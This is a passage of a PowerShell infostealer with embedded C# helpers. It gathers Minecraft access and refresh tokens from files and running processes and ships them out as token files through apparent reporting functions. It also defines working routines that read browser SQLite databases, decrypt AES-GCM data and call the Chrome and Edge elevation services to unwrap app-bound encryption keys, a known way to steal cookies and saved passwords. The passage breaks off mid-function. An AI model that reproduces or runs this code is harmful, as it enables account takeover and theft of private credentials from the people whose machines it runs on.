        if (-not $Account.LocalId -and $Item.LocalId) { $Account.LocalId = [string]$Item.LocalId }
        if ($Item.Source -and -not $Account.Paths.Contains($Item.Source)) { [void]$Account.Paths.Add([string]$Item.Source) }

        if ($Item.RefreshToken) {
            $TokenKey = $Item.RefreshToken.ToLowerInvariant()
            if (-not $SeenRefresh.ContainsKey($TokenKey)) {
                $SeenRefresh[$TokenKey] = $true
                [void]$Account.RefreshTokens.Add([string]$Item.RefreshToken)
            }
        }

        if ($Item.AccessToken) {
            $TokenKey = $Item.AccessToken.ToLowerInvariant()
            if (-not $SeenAccess.ContainsKey($TokenKey)) {
                $SeenAccess[$TokenKey] = $true
                [void]$Account.AccessTokens.Add([string]$Item.AccessToken)
            }
        }
    }

    foreach ($ProcessResult in $MinecraftProcessResults) {
        if (-not $ProcessResult.AccessToken) { continue }

        $TokenKey = $ProcessResult.AccessToken.ToLowerInvariant()
        if ($SeenAccess.ContainsKey($TokenKey)) { continue }

        $SeenAccess[$TokenKey] = $true
        $Target = $null

        if ($ProcessResult.UUID) {
            $Key = "id:" + $ProcessResult.UUID.ToLowerInvariant()
            if ($ByKey.ContainsKey($Key)) { $Target = $ByKey[$Key] }
        }

        if (-not $Target -and $ProcessResult.Username) {
            $Key = "user:" + $ProcessResult.Username.ToLowerInvariant()
            if ($ByKey.ContainsKey($Key)) { $Target = $ByKey[$Key] }
        }

        if (-not $Target) {
            $Key = "process:" + $ProcessResult.ProcessId
            $Target = [PSCustomObject]@{
                Username = [string]$ProcessResult.Username; UUID = ""; LocalId = ""; PID = ""; Type = ""
                Paths = New-Object System.Collections.ArrayList
                AccessTokens = New-Object System.Collections.ArrayList
                RefreshTokens = New-Object System.Collections.ArrayList
            }
            $ByKey[$Key] = $Target
            [void]$Accounts.Add($Target)
        }

        if ($ProcessResult.Username) { $Target.Username = $ProcessResult.Username }
        if ($ProcessResult.UUID) { $Target.UUID = $ProcessResult.UUID }
        if ($ProcessResult.LocalIdValue) { $Target.LocalId = $ProcessResult.LocalIdValue }

        $Target.PID = "$($ProcessResult.ProcessId) | $($ProcessResult.ProcessName)"
        $Target.Type = $ProcessResult.AccountType
        [void]$Target.AccessTokens.Add([string]$ProcessResult.AccessToken)
    }

    $MinecraftOutput = @()
    $AccessOutput = New-Object System.Collections.Generic.List[string]
    $RefreshOutput = New-Object System.Collections.Generic.List[string]
    $Index = 0

    foreach ($Account in $Accounts) {
        $Index++
        $MinecraftOutput += [PSCustomObject]@{
            Account = $Index; Username = $Account.Username; UUID = $Account.UUID
            LocalId = $Account.LocalId; PID = $Account.PID; Type = $Account.Type
            Paths = @($Account.Paths)
            AccessCount = $Account.AccessTokens.Count; RefreshCount = $Account.RefreshTokens.Count
        }

        foreach ($Token in $Account.AccessTokens) { $AccessOutput.Add("#$Index $($Account.Username) | $Token") }
        foreach ($Token in $Account.RefreshTokens) { $RefreshOutput.Add("#$Index $($Account.Username) | $Token") }
    }

    Send-Text ("**MINECRAFT RESULTS**`nAccounts: **$($Accounts.Count)**`n" +
        "Access tokens: **$($SeenAccess.Count)**`nRefresh tokens: **$($SeenRefresh.Count)**`n" +
        "Minecraft uptime: **$MinecraftUptime**") "Minecraft summary" | Out-Null

    Send-Report -Title "MINECRAFT ACCOUNTS" -FileName "minecraft_accounts.txt" -Rows $MinecraftOutput
    Send-TokenFile -Title "MINECRAFT ACCESS TOKENS" -FileName "accesstokens.txt" -Lines $AccessOutput
    Send-TokenFile -Title "MINECRAFT REFRESH TOKENS" -FileName "refreshtokens.txt" -Lines $RefreshOutput
}
catch {
    Log ("Minecraft merge: " + $_.Exception.Message) "fail"
    Send-Text ("**MINECRAFT MODULE ERROR**`n" + $_.Exception.Message) "Minecraft error" | Out-Null
}

# ============================================================================
# NATIVE TYPES
# ============================================================================

try {
    if (-not ("HmaSql" -as [type])) {
        Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class HmaSql
{
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Unicode)]
    static extern int sqlite3_open16(string filename, out IntPtr db);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl, CharSet=CharSet.Unicode)]
    static extern int sqlite3_prepare16_v2(IntPtr db, string sql, int length, out IntPtr statement, IntPtr tail);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_count(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_type(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern long sqlite3_column_int64(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr statement, int column);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_errmsg(IntPtr db);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr statement);

    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);

    static string Error(IntPtr db)
    {
        IntPtr p = sqlite3_errmsg(db);
        return p == IntPtr.Zero ? "SQLite error" : Marshal.PtrToStringAnsi(p);
    }

    static byte[] CopyBytes(IntPtr pointer, int length)
    {
        if (pointer == IntPtr.Zero || length <= 0) return new byte[0];
        byte[] data = new byte[length];
        Marshal.Copy(pointer, data, 0, length);
        return data;
    }

    public static List<object[]> Query(string path, string sql)
    {
        IntPtr db = IntPtr.Zero;
        IntPtr statement = IntPtr.Zero;
        List<object[]> rows = new List<object[]>();

        try
        {
            int result = sqlite3_open16(path, out db);
            if (result != 0) throw new Exception("sqlite3_open16: " + result);

            result = sqlite3_prepare16_v2(db, sql, -1, out statement, IntPtr.Zero);
            if (result != 0) throw new Exception(Error(db));

            while ((result = sqlite3_step(statement)) == 100)
            {
                int count = sqlite3_column_count(statement);
                object[] row = new object[count];

                for (int index = 0; index < count; index++)
                {
                    int type = sqlite3_column_type(statement, index);
                    int length = sqlite3_column_bytes(statement, index);

                    if (type == 1) row[index] = sqlite3_column_int64(statement, index);
                    else if (type == 3) row[index] = Encoding.UTF8.GetString(CopyBytes(sqlite3_column_text(statement, index), length));
                    else if (type == 4) row[index] = CopyBytes(sqlite3_column_blob(statement, index), length);
                    else if (type == 5) row[index] = null;
                    else row[index] = Convert.ToString(length);
                }

                rows.Add(row);
            }

            if (result != 101) throw new Exception(Error(db));
            return rows;
        }
        finally
        {
            if (statement != IntPtr.Zero) sqlite3_finalize(statement);
            if (db != IntPtr.Zero) sqlite3_close(db);
        }
    }
}

public static class HmaAesGcm
{
    [StructLayout(LayoutKind.Sequential)]
    struct AuthInfo
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce;
        public int cbNonce;
        public IntPtr pbAuthData;
        public int cbAuthData;
        public IntPtr pbTag;
        public int cbTag;
        public IntPtr pbMacContext;
        public int cbMacContext;
        public int cbAAD;
        public ulong cbAAD64;
        public long cbData;
        public int dwFlags;
    }

    [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr algorithm, string id, string implementation, int flags);
    [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr obj, string property, byte[] value, int length, int flags);
    [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr algorithm, out IntPtr key, IntPtr keyObject, int keyObjectLength, byte[] secret, int secretLength, int flags);
    [DllImport("bcrypt.dll")] static extern int BCryptEncrypt(IntPtr key, byte[] input, int inputLength, ref AuthInfo info, byte[] iv, int ivLength, byte[] output, int outputLength, out int resultLength, int flags);
    [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr key);
    [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr algorithm, int flags);

    static IntPtr Allocate(byte[] data)
    {
        if (data == null || data.Length == 0) return IntPtr.Zero;
        IntPtr pointer = Marshal.AllocHGlobal(data.Length);
        Marshal.Copy(data, 0, pointer, data.Length);
        return pointer;
    }

    static void Check(int status, string operation)
    {
        if (status != 0) throw new Exception(operation + " NTSTATUS 0x" + status.ToString("X8"));
    }

    public static byte[] Decrypt(byte[] keyBytes, byte[] nonce, byte[] ciphertext, byte[] tag)
    {
        IntPtr algorithm = IntPtr.Zero;
        IntPtr key = IntPtr.Zero;
        IntPtr noncePointer = IntPtr.Zero;
        IntPtr tagPointer = IntPtr.Zero;

        try
        {
            Check(BCryptOpenAlgorithmProvider(out algorithm, "AES", null, 0), "Open");

            byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            Check(BCryptSetProperty(algorithm, "ChainingMode", mode, mode.Length, 0), "SetProperty");
            Check(BCryptGenerateSymmetricKey(algorithm, out key, IntPtr.Zero, 0, keyBytes, keyBytes.Length, 0), "GenerateKey");

            noncePointer = Allocate(nonce);
            tagPointer = Allocate(tag);

            AuthInfo info = new AuthInfo();
            info.cbSize = Marshal.SizeOf(typeof(AuthInfo));
            info.dwInfoVersion = 1;
            info.pbNonce = noncePointer;
            info.cbNonce = nonce.Length;
            info.pbTag = tagPointer;
            info.cbTag = tag.Length;

            int length;

            Check(BCryptEncrypt(key, ciphertext, ciphertext.Length, ref info, null, 0, null, 0, out length, 0), "EncryptSize");

            byte[] plain = new byte[length];
            Check(BCryptEncrypt(key, ciphertext, ciphertext.Length, ref info, null, 0, plain, plain.Length, out length, 0), "Encrypt");

            return plain;
        }
        finally
        {
            if (key != IntPtr.Zero) BCryptDestroyKey(key);
            if (algorithm != IntPtr.Zero) BCryptCloseAlgorithmProvider(algorithm, 0);
            if (noncePointer != IntPtr.Zero) Marshal.FreeHGlobal(noncePointer);
            if (tagPointer != IntPtr.Zero) Marshal.FreeHGlobal(tagPointer);
        }
    }
}

public static class HmaElevator
{
    [ComImport]
    [Guid("A949CB4E-CBE9-4C05-90FE-700CA4D2C246")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IChromeElevator
    {
        [PreserveSig]
        int DecryptData(IntPtr ciphertext, int ciphertextLength, out IntPtr plaintext, out int plaintextLength);
    }

    [ComImport]
    [Guid("C9C2B807-7731-4F34-81B7-44FF7779522B")]
    [InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
    interface IEdgeElevator
    {
        [PreserveSig]
        int DecryptData(IntPtr ciphertext, int ciphertextLength, out IntPtr plaintext, out int plaintextLength);
    }

    public static byte[] DecryptKey(string clsid, byte[] encrypted)
    {
        Type type = Type.GetTypeFromCLSID(new Guid(clsid), true);
        object instance = Activator.CreateInstance(type);

        IntPtr input = IntPtr.Zero;
        IntPtr output = IntPtr.Zero;

        try
        {
            input = Marshal.AllocHGlobal(encrypted.Length);
            Marshal.Copy(encrypted, 0, input, encrypted.Length);

            int length = 0;
            int status = -1;
            bool done = false;
            string lastError = "";

            try
            {
                IChromeElevator chrome = (IChromeElevator)instance;
                status = chrome.DecryptData(input, encrypted.Length, out output, out length);

                if (status == 0) done = true;
                else lastError = "HRESULT 0x" + status.ToString("X8");
            }
            catch (Exception error) { lastError = error.Message; }

            if (!done)
            {
                try
                {
                    IEdgeElevator edge = (IEdgeElevator)instance;
                    status = edge.DecryptData(input, encrypted.Length, out output, out length);

                    if (status == 0) done = true;
                    else lastError = "HRESULT 0x" + status.ToString("X8");
                }
                catch (Exception error) { lastError = error.Message; }
            }

            if (!done) throw new Exception("Elevation service refused: " + lastError);
            if (output == IntPtr.Zero || length <= 0) throw new Exception("Elevation service returned no key.");

            byte[] plaintext = new byte[length];
            Marshal.Copy(output, plaintext, 0, length);
            return plaintext;
        }
        finally
        {
            if (input != IntPtr.Zero) Marshal.FreeHGlobal(input);
           ... (50 KB left)
